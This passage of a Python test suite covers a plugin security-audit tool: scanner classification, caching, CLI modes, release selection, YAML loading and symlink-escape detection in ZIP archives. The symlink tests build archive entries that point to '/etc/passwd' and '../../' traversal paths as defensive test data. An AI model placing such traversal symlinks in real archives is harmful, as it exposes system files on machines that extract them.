                return_value=(ap.ScannerStatus(name="semgrep", status="skipped"), []),
            ),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {"ref": "v1.0.0", "checked": True},
                    [],
                    ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                ),
            ),
        ):
            report = ap.audit_repository(
                "https://github.com/owner/my-plugin",
                policy=ap._default_policy(),
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.plugin_name, "ZipOnlyPlugin")

    def test_missing_metadata_does_not_crash(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("my-plugin/main.py", "# hello world\n")
        zip_data = buf.getvalue()
        meta = {"default_branch": "main", "archived": False}
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/plugin.zip",
                }
            ],
        }

        def fake_download(url, dest_path, policy=None):
            del url, policy
            Path(dest_path).write_bytes(zip_data)
            import hashlib

            return hashlib.sha256(zip_data).hexdigest()

        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=self._build_source_snapshot(
                    plugin_json=None,
                    package_json=None,
                    commit_sha="commit123",
                    repository="https://github.com/owner/my-plugin",
                ),
            ),
            patch.object(
                ap,
                "run_clamav",
                return_value=(ap.ScannerStatus(name="clamav", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_trivy",
                return_value=(ap.ScannerStatus(name="trivy", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_semgrep",
                return_value=(ap.ScannerStatus(name="semgrep", status="skipped"), []),
            ),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {"ref": "v1.0.0", "checked": True},
                    [],
                    ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                ),
            ),
        ):
            report = ap.audit_repository(
                "https://github.com/owner/my-plugin",
                policy=ap._default_policy(),
                exceptions=[],
                skip_cache=True,
            )
        self.assertNotEqual(report.final_classification, "AUDIT_ERROR")
        self.assertTrue(
            any(f.rule_id == "MISSING_RELEASE_METADATA" for f in report.findings)
        )

    def test_required_source_diff_failure_is_audit_error(self):
        zip_data = self._make_simple_zip()
        meta = {"default_branch": "main", "archived": False}
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/plugin.zip",
                }
            ],
        }

        def fake_download(url, dest_path, policy=None):
            del url, policy
            Path(dest_path).write_bytes(zip_data)
            import hashlib

            return hashlib.sha256(zip_data).hexdigest()

        policy = ap._default_policy()
        policy["scanners"]["source_artifact_diff"] = {"enabled": True, "required": True}
        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=self._build_source_snapshot(
                    plugin_json=None,
                    package_json=None,
                    commit_sha="commit123",
                    repository="https://github.com/owner/my-plugin",
                ),
            ),
            patch.object(
                ap,
                "run_clamav",
                return_value=(ap.ScannerStatus(name="clamav", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_trivy",
                return_value=(ap.ScannerStatus(name="trivy", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_semgrep",
                return_value=(ap.ScannerStatus(name="semgrep", status="skipped"), []),
            ),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {"ref": "v1.0.0", "checked": False},
                    [],
                    ap.ScannerStatus(
                        name="source-artifact-diff", status="failed", detail="x"
                    ),
                ),
            ),
        ):
            report = ap.audit_repository(
                "https://github.com/owner/my-plugin",
                policy=policy,
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")

    def test_optional_source_diff_failure_is_pass_with_warnings(self):
        zip_data = self._make_simple_zip()
        meta = {"default_branch": "main", "archived": False}
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/plugin.zip",
                }
            ],
        }

        def fake_download(url, dest_path, policy=None):
            del url, policy
            Path(dest_path).write_bytes(zip_data)
            import hashlib

            return hashlib.sha256(zip_data).hexdigest()

        policy = ap._default_policy()
        policy["scanners"]["source_artifact_diff"] = {
            "enabled": True,
            "required": False,
        }
        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=self._build_source_snapshot(
                    plugin_json=None,
                    package_json=None,
                    commit_sha="commit123",
                    repository="https://github.com/owner/my-plugin",
                ),
            ),
            patch.object(
                ap,
                "run_clamav",
                return_value=(ap.ScannerStatus(name="clamav", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_trivy",
                return_value=(ap.ScannerStatus(name="trivy", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_semgrep",
                return_value=(ap.ScannerStatus(name="semgrep", status="skipped"), []),
            ),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {"ref": "v1.0.0", "checked": False},
                    [],
                    ap.ScannerStatus(
                        name="source-artifact-diff", status="failed", detail="x"
                    ),
                ),
            ),
        ):
            report = ap.audit_repository(
                "https://github.com/owner/my-plugin",
                policy=policy,
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.final_classification, "PASS_WITH_WARNINGS")
        self.assertTrue(
            any(
                s.name == "source-artifact-diff" and s.status == "failed"
                for s in report.scanner_statuses
            )
        )
        self.assertTrue(report.source_artifact_diff.get("checked") is False)


# ---------------------------------------------------------------------------
# Cache
# ---------------------------------------------------------------------------


class TestAuditCache(unittest.TestCase):
    def test_cache_key_is_deterministic(self):
        key1 = ap._cache_key(
            "https://github.com/owner/repo", "v1.0.0", "abc123", "ctx123", "commit123"
        )
        key2 = ap._cache_key(
            "https://github.com/owner/repo", "v1.0.0", "abc123", "ctx123", "commit123"
        )
        self.assertEqual(key1, key2)

    def test_cache_miss_returns_none(self):
        with tempfile.TemporaryDirectory() as tmp:
            result = ap.load_cached_report(
                tmp, "https://github.com/x/y", "v1", "abc", "ctx123", "commit123"
            )
            self.assertIsNone(result)

    def test_cache_roundtrip(self):
        report = ap.AuditReport(
            audit_timestamp="2026-01-01T00:00:00Z",
            repository="https://github.com/owner/repo",
            release="v1.0.0",
            artifact_sha256="a" * 64,
            final_classification="PASS",
        )
        with tempfile.TemporaryDirectory() as tmp:
            ap.save_cached_report(tmp, report, "v1.0.0@99", "ctx123", "commit123")
            loaded = ap.load_cached_report(
                tmp,
                "https://github.com/owner/repo",
                "v1.0.0@99",
                "a" * 64,
                "ctx123",
                "commit123",
            )
        self.assertIsNotNone(loaded)
        self.assertEqual(loaded.final_classification, "PASS")

    def test_different_sha_causes_cache_miss(self):
        report = ap.AuditReport(
            audit_timestamp="2026-01-01T00:00:00Z",
            repository="https://github.com/owner/repo",
            release="v1.0.0",
            artifact_sha256="a" * 64,
            final_classification="PASS",
        )
        with tempfile.TemporaryDirectory() as tmp:
            ap.save_cached_report(tmp, report, "v1.0.0@99", "ctx123", "commit123")
            loaded = ap.load_cached_report(
                tmp,
                "https://github.com/owner/repo",
                "v1.0.0@99",
                "b" * 64,  # different SHA
                "ctx123",
                "commit123",
            )
        self.assertIsNone(loaded)


# ---------------------------------------------------------------------------
# CLI argument handling
# ---------------------------------------------------------------------------


class TestCLI(unittest.TestCase):
    def test_missing_mode_exits_error(self):
        with self.assertRaises(SystemExit) as ctx:
            ap.main([])
        self.assertNotEqual(ctx.exception.code, 0)

    def test_infrastructure_error_exits_1(self):
        """A repository-local enumeration error publishes output and exits 4."""
        error_report = ap.AuditReport(
            repository="https://github.com/owner/repo",
            final_classification="AUDIT_ERROR",
            completion_status="incomplete",
            error_scope="repository",
            errors=["network down"],
        )
        with (
            patch.object(
                ap, "read_repo_urls", return_value=["https://github.com/owner/repo"]
            ),
            patch.object(ap, "build_audit_worklist", return_value=([], [error_report])),
            tempfile.TemporaryDirectory() as tmp,
        ):
            code = ap.main(
                [
                    "--all",
                    "--plugins-file",
                    __file__,  # any existing file
                    "--output-dir",
                    tmp,
                    "--skip-cache",
                ]
            )
        self.assertEqual(code, 4)

    def test_report_only_mode_does_not_exit_2_on_block(self):
        """In report-only mode, BLOCK findings must not exit 2."""
        policy = ap._default_policy()
        policy["enforcement"]["mode"] = "report-only"

        block_report = ap.AuditReport(
            audit_timestamp="2026-01-01T00:00:00Z",
            repository="https://github.com/owner/bad-plugin",
            final_classification="BLOCK",
            artifact_sha256="a" * 64,
            completion_status="completed",
        )
        release = {
            "id": 1,
            "tag_name": "v1",
            "assets": [{"id": 10, "name": "plugin.zip"}],
        }
        work_item = ap.AuditWorkItem("https://github.com/owner/bad-plugin", release, {})

        with (
            patch.object(ap, "load_policy", return_value=policy),
            patch.object(ap, "load_allowlist", return_value=[]),
            patch.object(
                ap,
                "read_repo_urls",
                return_value=["https://github.com/owner/bad-plugin"],
            ),
            patch.object(ap, "build_audit_worklist", return_value=([work_item], [])),
            patch.object(ap, "audit_release", return_value=block_report),
            tempfile.TemporaryDirectory() as tmp,
        ):
            code = ap.main(
                [
                    "--all",
                    "--plugins-file",
                    __file__,
                    "--output-dir",
                    tmp,
                    "--skip-cache",
                ]
            )
        self.assertEqual(code, 0)

    def test_prepare_main_valid_selector_shapes(self):
        source_revision = "b" * 40
        expected_fp = "f" * 64
        valid_cases = (
            (
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--all",
                    "--source-revision",
                    source_revision,
                ],
                "--all",
            ),
            (
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--changed",
                    "--base-ref",
                    "HEAD~1",
                    "--source-revision",
                    source_revision,
                ],
                "--changed",
            ),
            (
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--repository",
                    "https://github.com/owner/repo",
                    "--source-revision",
                    source_revision,
                ],
                "--repository",
            ),
            (
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--repository",
                    "https://github.com/owner/repo",
                    "--latest-only",
                    "--source-revision",
                    source_revision,
                ],
                "--repository",
            ),
        )
        for args_template, mode in valid_cases:
            with tempfile.TemporaryDirectory() as tmp:
                worklist_path = str(Path(tmp) / "worklist.json")
                github_output = Path(tmp) / "github_output"
                args = [
                    arg if arg != "worklist.json" else worklist_path
                    for arg in args_template
                ]
                stdout = io.StringIO()
                stderr = io.StringIO()
                with (
                    patch.object(sys, "stdout", stdout),
                    patch.object(sys, "stderr", stderr),
                    patch.dict(
                        os.environ,
                        {"GITHUB_OUTPUT": str(github_output)},
                        clear=False,
                    ),
                    patch.object(
                        ap,
                        "read_all_repo_urls",
                        return_value=["https://github.com/owner/repo"],
                    ) as read_repo_urls,
                    patch.object(
                        ap,
                        "get_changed_repos",
                        return_value=["https://github.com/owner/repo"],
                    ) as get_changed_repos,
                    patch.object(
                        ap.audit_worklist,
                        "prepare_audit_worklist",
                        return_value=(expected_fp, {}),
                    ) as prepare_audit_worklist,
                ):
                    code = ap.main(args)

                self.assertEqual(code, 0)
                self.assertEqual(
                    stdout.getvalue(), f"worklist_fingerprint={expected_fp}\n"
                )
                self.assertFalse(stderr.getvalue())
                self.assertFalse(github_output.exists())
                self.assertEqual(prepare_audit_worklist.call_count, 1)

                if mode == "--all":
                    read_repo_urls.assert_called_once_with(
                        "additional_plugins.txt", "store_plugins.txt"
                    )
                    get_changed_repos.assert_not_called()
                elif mode == "--changed":
                    read_repo_urls.assert_not_called()
                    get_changed_repos.assert_called_once_with(
                        "additional_plugins.txt", "HEAD~1", "store_plugins.txt"
                    )
                else:
                    read_repo_urls.assert_not_called()
                    get_changed_repos.assert_not_called()

    def test_prepare_main_rejects_missing_selector(self):
        with self.assertRaises(SystemExit):
            ap.main(
                ["--prepare-worklist", "worklist.json", "--source-revision", "a" * 40]
            )

    def test_prepare_main_returns_exit_one_when_every_repository_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            worklist_path = str(Path(tmp) / "worklist.json")
            with (
                patch.object(
                    ap,
                    "read_repo_urls",
                    return_value=[
                        "https://github.com/owner/broken-a",
                        "https://github.com/owner/broken-b",
                    ],
                ),
                patch.object(
                    ap,
                    "get_repo_metadata",
                    side_effect=lambda owner, repo: {
                        "full_name": f"{owner}/{repo}",
                        "archived": False,
                    },
                ),
                patch.object(
                    ap.audit_worklist,
                    "resolve_repository_tags_via_ls_remote",
                    side_effect=RuntimeError("git ls-remote failed"),
                ),
            ):
                code = ap.main(
                    [
                        "--prepare-worklist",
                        worklist_path,
                        "--all",
                        "--source-revision",
                        "a" * 40,
                    ]
                )

            self.assertEqual(code, 1)
            self.assertFalse(Path(worklist_path).exists())

    def test_prepare_main_rejects_changed_without_base_ref(self):
        with self.assertRaises(SystemExit):
            ap.main(
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--changed",
                    "--source-revision",
                    "a" * 40,
                ]
            )

    def test_prepare_main_rejects_latest_only_without_repository(self):
        with self.assertRaises(SystemExit):
            ap.main(
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--all",
                    "--latest-only",
                    "--source-revision",
                    "a" * 40,
                ]
            )

    def test_prepare_main_rejects_invalid_base_ref_combo(self):
        with self.assertRaises(SystemExit):
            ap.main(
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--repository",
                    "https://github.com/owner/repo",
                    "--base-ref",
                    "HEAD~1",
                    "--source-revision",
                    "a" * 40,
                ]
            )

    def test_prepare_main_rejects_prepare_with_other_modes(self):
        with self.assertRaises(SystemExit):
            ap.main(
                [
                    "--prepare-worklist",
                    "worklist.json",
                    "--all",
                    "--aggregate-reports",
                    "report.json",
                    "--source-revision",
                    "a" * 40,
                ]
            )

    def test_prepare_main_changed_empty_is_real_main_path_no_scans(self):
        with tempfile.TemporaryDirectory() as tmp:
            worklist_path = str(Path(tmp) / "worklist.json")
            github_output = Path(tmp) / "github_output"
            stdout = io.StringIO()
            stderr = io.StringIO()
            with (
                patch.object(sys, "stdout", stdout),
                patch.object(sys, "stderr", stderr),
                patch.dict(
                    os.environ,
                    {"GITHUB_OUTPUT": str(github_output)},
                    clear=False,
                ),
                patch.object(
                    ap,
                    "read_repo_urls",
                    side_effect=AssertionError("read_repo_urls should not be called"),
                ) as read_repo_urls,
                patch.object(
                    ap,
                    "get_changed_repos",
                    return_value=[],
                ) as get_changed_repos,
                patch.object(
                    ap,
                    "get_repo_metadata",
                    return_value={"full_name": "owner/repo", "archived": False},
                ) as get_repo_metadata,
                patch.object(
                    ap, "get_releases", return_value=[{"tag_name": "v1"}]
                ) as get_releases,
                patch.object(
                    ap.audit_worklist,
                    "resolve_repository_tags_via_ls_remote",
                    return_value={"v1": "a" * 40},
                ) as resolve_tags,
                patch.object(
                    ap.audit_worklist,
                    "_resolve_base_ref_to_commit",
                    return_value="d" * 40,
                ) as resolve_base_ref,
            ):
                code = ap.main(
                    [
                        "--prepare-worklist",
                        worklist_path,
                        "--changed",
                        "--base-ref",
                        "HEAD",
                        "--source-revision",
                        "a" * 40,
                    ]
                )

            self.assertEqual(code, 0)
            payload = json.loads(Path(worklist_path).read_text(encoding="utf-8"))
            self.assertEqual(
                stdout.getvalue(), f"worklist_fingerprint={payload['fingerprint']}\n"
            )
            self.assertFalse(stderr.getvalue())
            self.assertFalse(github_output.exists())
            resolve_base_ref.assert_called_once_with("HEAD", 300)
            read_repo_urls.assert_not_called()
            self.assertEqual(get_changed_repos.call_count, 1)
            get_changed_repos.assert_called_with(
                "additional_plugins.txt", "HEAD", "store_plugins.txt"
            )
            get_repo_metadata.assert_not_called()
            get_releases.assert_not_called()
            resolve_tags.assert_not_called()


# ---------------------------------------------------------------------------
# find_best_release
# ---------------------------------------------------------------------------


class TestFindBestRelease(unittest.TestCase):
    def _make_release(self, tag: str, prerelease: bool, zips: int) -> dict:
        assets = [
            {"name": f"plugin{i}.zip", "browser_download_url": f"https://x/{i}.zip"}
            for i in range(zips)
        ]
        return {"tag_name": tag, "prerelease": prerelease, "assets": assets}

    def test_selects_latest_stable_with_one_zip(self):
        releases = [
            self._make_release("v2.0.0", False, 1),
            self._make_release("v1.0.0", False, 1),
        ]
        r = ap.find_best_release(releases)
        self.assertEqual(r["tag_name"], "v2.0.0")

    def test_skips_releases_with_zero_zips(self):
        releases = [
            self._make_release("v2.0.0", False, 0),
            self._make_release("v1.0.0", False, 1),
        ]
        r = ap.find_best_release(releases)
        self.assertEqual(r["tag_name"], "v1.0.0")

    def test_skips_releases_with_multiple_zips(self):
        releases = [
            self._make_release("v2.0.0", False, 2),
            self._make_release("v1.0.0", False, 1),
        ]
        r = ap.find_best_release(releases)
        self.assertEqual(r["tag_name"], "v1.0.0")

    def test_falls_back_to_prerelease_if_no_stable(self):
        releases = [self._make_release("v1.0.0-beta.1", True, 1)]
        r = ap.find_best_release(releases)
        self.assertIsNotNone(r)

    def test_no_eligible_release_returns_none(self):
        releases = [self._make_release("v1.0.0", False, 0)]
        self.assertIsNone(ap.find_best_release(releases))


# ---------------------------------------------------------------------------
# YAML loading (PyYAML-based)
# ---------------------------------------------------------------------------


class TestYamlLoading(unittest.TestCase):
    """Verify that _load_yaml uses PyYAML and preserves native types."""

    def _write(self, content: str) -> str:
        fd, path = tempfile.mkstemp(suffix=".yml")
        try:
            os.write(fd, content.encode())
        finally:
            os.close(fd)
        return path

    def test_integer_types_preserved(self):
        path = self._write(
            "archive:\n"
            "  max_files: 10000\n"
            "  max_uncompressed_bytes: 1073741824 # 1 GiB\n"
            "  max_compression_ratio: 200\n"
        )
        try:
            data = ap._load_yaml(path)
            self.assertIsInstance(data["archive"]["max_files"], int)
            self.assertEqual(data["archive"]["max_files"], 10000)
            self.assertIsInstance(data["archive"]["max_uncompressed_bytes"], int)
            self.assertEqual(data["archive"]["max_uncompressed_bytes"], 1073741824)
            self.assertIsInstance(data["archive"]["max_compression_ratio"], int)
            self.assertEqual(data["archive"]["max_compression_ratio"], 200)
        finally:
            os.unlink(path)

    def test_list_of_mappings_preserved(self):
        path = self._write(
            "version: '1'\n"
            "exceptions:\n"
            "  - repository: owner/repository\n"
            "    release: 1.0.0\n"
            "    artifact_sha256: abc123\n"
            "    rule: ROOT_ACCESS\n"
            "    reason: Required privileged helper\n"
            "    approved_by: zany130\n"
            "    expires: 2026-12-31\n"
        )
        try:
            data = ap._load_yaml(path)
            self.assertIsInstance(data["exceptions"], list)
            self.assertEqual(len(data["exceptions"]), 1)
            entry = data["exceptions"][0]
            self.assertIsInstance(entry, dict)
            self.assertEqual(entry["repository"], "owner/repository")
            self.assertEqual(entry["rule"], "ROOT_ACCESS")
        finally:
            os.unlink(path)

    def test_inline_comments_ignored(self):
        path = self._write(
            "key: value  # this is a comment\nnumber: 42   # another comment\n"
        )
        try:
            data = ap._load_yaml(path)
            self.assertEqual(data["key"], "value")
            self.assertEqual(data["number"], 42)
        finally:
            os.unlink(path)

    def test_boolean_preserved(self):
        path = self._write("enabled: true\ndisabled: false\n")
        try:
            data = ap._load_yaml(path)
            self.assertIs(data["enabled"], True)
            self.assertIs(data["disabled"], False)
        finally:
            os.unlink(path)

    def test_null_preserved(self):
        path = self._write("nothing: null\n")
        try:
            data = ap._load_yaml(path)
            self.assertIsNone(data["nothing"])
        finally:
            os.unlink(path)

    def test_non_mapping_top_level_raises(self):
        path = self._write("- item1\n- item2\n")
        try:
            with self.assertRaises(ValueError):
                ap._load_yaml(path)
        finally:
            os.unlink(path)

    def test_malformed_yaml_raises(self):
        path = self._write("key: [\n")  # unclosed bracket
        try:
            import yaml as _yaml

            with self.assertRaises((_yaml.YAMLError, ValueError)):
                ap._load_yaml(path)
        finally:
            os.unlink(path)


# ---------------------------------------------------------------------------
# Symlink boundary validation
# ---------------------------------------------------------------------------


class TestSymlinkBoundaryValidation(unittest.TestCase):
    """Regression tests for symlink escape detection in ZIP inspection."""

    def _make_symlink_zip(self, link_name: str, target: str) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            info = zipfile.ZipInfo(link_name)
            # Set Unix symlink type bits (0xA in the high nibble of external_attr).
            info.external_attr = 0xA0000000
            zf.writestr(info, target)
        return buf.getvalue()

    def _check(self, link_name: str, target: str) -> list:
        data = self._make_symlink_zip(link_name, target)
        path = _make_temp_zip(data)
        try:
            _, findings = ap.inspect_zip(path)
        finally:
            os.unlink(path)
        return [f for f in findings if f.rule_id == "ARCHIVE_ESCAPE_SYMLINK"]

    def test_dotdot_escape_detected(self):
        findings = self._check("plugin/link", "../../etc/passwd")
        self.assertTrue(
            len(findings) > 0, "Expected ARCHIVE_ESCAPE_SYMLINK for ../../etc/passwd"
        )

    def test_dotdot_extract2_escape_detected(self):
        findings = self._check("plugin/link", "../../extract2/evil")
        self.assertTrue(
            len(findings) > 0, "Expected ARCHIVE_ESCAPE_SYMLINK for ../../extract2/evil"
        )

    def test_dotdot_extract_evil_escape_detected(self):
        findings = self._check("plugin/link", "../../extract-evil/evil")
        self.assertTrue(
            len(findings) > 0,
            "Expected ARCHIVE_ESCAPE_SYMLINK for ../../extract-evil/evil",
        )

    def test_absolute_target_blocked(self):
        findings = self._check("plugin/link", "/etc/passwd")
        self.assertTrue(
            len(findings) > 0,
            "Expected ARCHIVE_ESCAPE_SYMLINK for absolute /etc/passwd",
        )

    def test_safe_looking_escape_detected(self):
        # ../safe-looking/../../evil resolves to /extract/../evil = /evil — outside base
        findings = self._check("plugin/link", "../safe-looking/../../evil")
        self.assertTrue(
            len(findings) > 0,
            "Expected escape detection for ../safe-looking/../../evil",
        )

    def test_valid_internal_symlink_passes(self):
        # A symlink that stays inside the extraction base.
        findings = self._check("plugin/link", "../plugin/other.py")
        self.assertEqual(findings, [], "Valid internal symlink should not be flagged")

    def test_null_byte_in_target_blocked(self):
        data = self._make_symlink_zip("plugin/link", "safe\x00evil")
        path = _make_temp_zip(data)
        try:
            _, findings = ap.inspect_zip(path)
        finally:
            os.unlink(path)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("ARCHIVE_ESCAPE_SYMLINK", rule_ids)


# ---------------------------------------------------------------------------
# Required scanner fail-closed behaviour
# ---------------------------------------------------------------------------


class TestRequiredScannerFailClosed(unittest.TestCase):
    """Required scanner unavailable/failed → AUDIT_ERROR."""

    def _policy_with(
        self,
        clamav_enabled=True,
        clamav_required=True,
        trivy_enabled=True,
        trivy_required=True,
    ) -> dict:
        p = ap._default_policy()
        p["scanners"]["clamav"] = {
            "enabled": clamav_enabled,
            "required": clamav_required,
        }
        p["scanners"]["trivy"] = {"enabled": trivy_enabled, "required": trivy_required}
        p["scanners"]["semgrep"] = {"enabled": False, "required": False}
        p["scanners"]["osv_scanner"] = {"enabled": False, "required": False}
        return p

    def test_required_clamav_unavailable_is_audit_error(self):
        policy = self._policy_with(clamav_required=True)
        statuses = [
            ap.ScannerStatus(name="clamav", status="unavailable"),
            ap.ScannerStatus(name="trivy", status="passed"),
        ]
        cls, _ = ap.classify_findings([], scanner_statuses=statuses, policy=policy)
        self.assertEqual(cls, "AUDIT_ERROR")

    def test_required_clamav_failed_is_audit_error(self):
        policy = self._policy_with(clamav_required=True)
        statuses = [
            ap.ScannerStatus(name="clamav", status="failed"),
            ap.ScannerStatus(name="trivy", status="passed"),
        ]
        cls, _ = ap.classify_findings([], scanner_statuses=statuses, policy=policy)
        self.assertEqual(cls, "AUDIT_ERROR")

    def test_required_trivy_failed_is_audit_error(self):
        policy = self._policy_with(trivy_required=True)
        statuses = [
            ap.ScannerStatus(name="clamav", status="passed"),
            ap.ScannerStatus(name="trivy", status="failed"),
        ]
        cls, _ = ap.classify_findings([], scanner_statuses=statuses, policy=policy)
        self.assertEqual(cls, "AUDIT_ERROR")

    def test_optional_semgrep_unavailable_is_not_audit_error(self):
        policy = self._policy_with()
        policy["scanners"]["semgrep"] = {"enabled": True, "required": False}
        statuses = [
            ap.ScannerStatus(name="clamav", status="passed"),
            ap.ScannerStatus(name="trivy", status="passed"),
            ap.ScannerStatus(name="semgrep", status="unavailable"),
        ]
        cls, _ = ap.classify_findings([], scanner_statuses=statuses, policy=policy)
        self.assertNotEqual(cls, "AUDIT_ERROR")

    def test_disabled_scanner_skipped_no_error(self):
        policy = self._policy_with()
        policy["scanners"]["semgrep"] = {"enabled": False, "required": False}
        statuses = [
            ap.ScannerStatus(name="clamav", status="passed"),
            ap.ScannerStatus(name="trivy", status="passed"),
            ap.ScannerStatus(name="semgrep", status="skipped"),
        ]
        cls, _ = ap.classify_findings([], scanner_statuses=statuses, policy=policy)
        self.assertEqual(cls, "PASS")

    def test_malware_found_by_clamav_is_block(self):
        policy = self._policy_with()
        statuses = [
            ap.ScannerStatus(name="clamav", status="found_issue"),
            ap.ScannerStatus(name="trivy", status="passed"),
        ]
        findings = [
            ap.Finding(
                rule_id="MALWARE",
                severity="critical",
                classification="BLOCK",
                path="<redacted>/evil.py",
                line=0,
                message="ClamAV detected malware",
                evidence="Eicar-Test-Signature",
                scanner="clamav",
            )
        ]
        cls, _ = ap.classify_findings(
            findings, scanner_statuses=statuses, policy=policy
        )
        self.assertEqual(cls, "BLOCK")


# ---------------------------------------------------------------------------
# Trivy structured findings
# ---------------------------------------------------------------------------


class TestTrivyStructuredFindings(unittest.TestCase):
    """run_trivy must produce Finding objects with correct classification."""

    def _policy(self, block_sev="critical", review_sev="high") -> dict:
        p = ap._default_policy()
        p["vulnerabilities"]["block_severity"] = block_sev
        p["vulnerabilities"]["review_severity"] = review_sev
        return p

    def _trivy_json(self, vulns: list) -> str:
        return json.dumps(
            {"Results": [{"Target": "package-lock.json", "Vulnerabilities": vulns}]}
        )

    def _vuln(self, sev: str, vuln_id: str = "CVE-2024-0001") -> dict:
        return {
            "VulnerabilityID": vuln_id,
            "PkgName": "libfoo",
            "InstalledVersion": "1.0",
            "FixedVersion": "1.1",
            "Severity": sev.upper(),
            "References": ["https://nvd.nist.gov/vuln/detail/" + vuln_id],
            "Title": f"Test vulnerability ({sev})",
        }

    def _run(self, stdout: str, ok: bool = True, policy: dict = None) -> tuple:
        if policy is None:
            policy = self._policy()
        with (
            patch("shutil.which", return_value="/usr/bin/trivy"),
            patch.object(ap, "_run_scanner", return_value=(ok, stdout, "")),
        ):
            return ap.run_trivy("/tmp/fake", policy)

    def test_no_vulnerabilities_returns_passed(self):
        status, findings = self._run(self._trivy_json([]))
        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])

    def test_critical_vuln_is_block(self):
        status, findings = self._run(self._trivy_json([self._vuln("critical")]))
        self.assertEqual(status.status, "found_issue")
        self.assertTrue(any(f.classification == "BLOCK" for f in findings))

    def test_high_vuln_is_manual_review(self):
        status, findings = self._run(self._trivy_json([self._vuln("high")]))
        self.assertEqual(status.status, "found_issue")
        self.assertTrue(any(f.classification == "MANUAL_REVIEW" for f in findings))

    def test_medium_vuln_is_pass_with_warnings(self):
        status, findings = self._run(self._trivy_json([self._vuln("medium")]))
        self.assertEqual(status.status, "found_issue")
        self.assertTrue(any(f.classification == "PASS_WITH_WARNINGS" for f in findings))

    def test_invalid_json_is_failed(self):
        status, findings = self._run("not json", ok=False)
        self.assertEqual(status.status, "failed")
        self.assertEqual(findings, [])

    def test_nonzero_exit_no_output_is_failed(self):
        status, findings = self._run("", ok=False)
        self.assertEqual(status.status, "failed")
        self.assertEqual(findings, [])

    def test_findings_preserved_but_status_failed_with_nonzero_exit(self):
        stdout = self._trivy_json([self._vuln("critical")])
        status, findings = self._run(stdout, ok=False)
        self.assertEqual(status.status, "failed")
        self.assertTrue(len(findings) > 0)

    def test_scans_artifact_and_exact_commit_source_lockfile(self):
        scanned_paths = []
        supplied_policy = self._policy()
        with (
            tempfile.TemporaryDirectory() as artifact_dir,
            tempfile.TemporaryDirectory() as source_dir,
        ):
            Path(artifact_dir, "package-lock.json").write_text("artifact-lock")
            Path(source_dir, "package-lock.json").write_text("source-lock")

            def fake_scanner(args, _name, timeout=120):
                scan_path = Path(args[-1])
                scanned_paths.append(scan_path)
                if any(scan_path.rglob("package-lock.json")):
                    return True, self._trivy_json([self._vuln("high")]), ""
                return True, self._trivy_json([]), ""

            with (
                patch("shutil.which", return_value="/usr/bin/trivy"),
                patch.object(ap, "_run_scanner", side_effect=fake_scanner),
            ):
                status, findings = ap.run_trivy(
                    artifact_dir,
                    supplied_policy,
                    source_root=source_dir,
                )

        self.assertEqual(len(scanned_paths), 2)
        self.assertEqual(status.status, "found_issue")
        self.assertEqual(len(findings), 2)
        paths = {finding.path for finding in findings}
        self.assertTrue(any(path.startswith("source:") for path in paths))
        self.assertTrue(any(path.startswith("artifact:") for path in paths))
        self.assertIn("source", status.detail)
        self.assertIn("artifact", status.detail)

    def test_scans_artifact_and_prepared_source_root_without_fetch(self):
        scanned_paths = []
        supplied_policy = self._policy()
        with (
            tempfile.TemporaryDirectory() as artifact_dir,
            tempfile.TemporaryDirectory() as source_dir,
        ):
            Path(artifact_dir, "package-lock.json").write_text("artifact-lock")
            Path(source_dir, "package-lock.json").write_text("source-lock")

            def fake_scanner(args, _name, timeout=120):
                scanned_paths.append(Path(args[-1]))
                return True, self._trivy_json([self._vuln("high")]), ""

            with (
                patch("shutil.which", return_value="/usr/bin/trivy"),
                patch.object(ap, "_run_scanner", side_effect=fake_scanner),
            ):
                status, findings = ap.run_trivy(
                    artifact_dir,
                    supplied_policy,
